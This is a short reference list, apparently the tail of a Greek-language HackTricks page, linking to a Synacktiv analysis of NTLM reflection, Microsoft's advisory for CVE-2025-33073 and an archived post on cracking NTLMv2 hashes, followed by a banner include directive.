- [5] [Η ανακατεύθυνση NTLM είναι νεκρή, ζήτω η ανακατεύθυνση NTLM!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [Παραβίαση κατακερματισμού NTLMv2 – 801Labs (Internet Archive)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
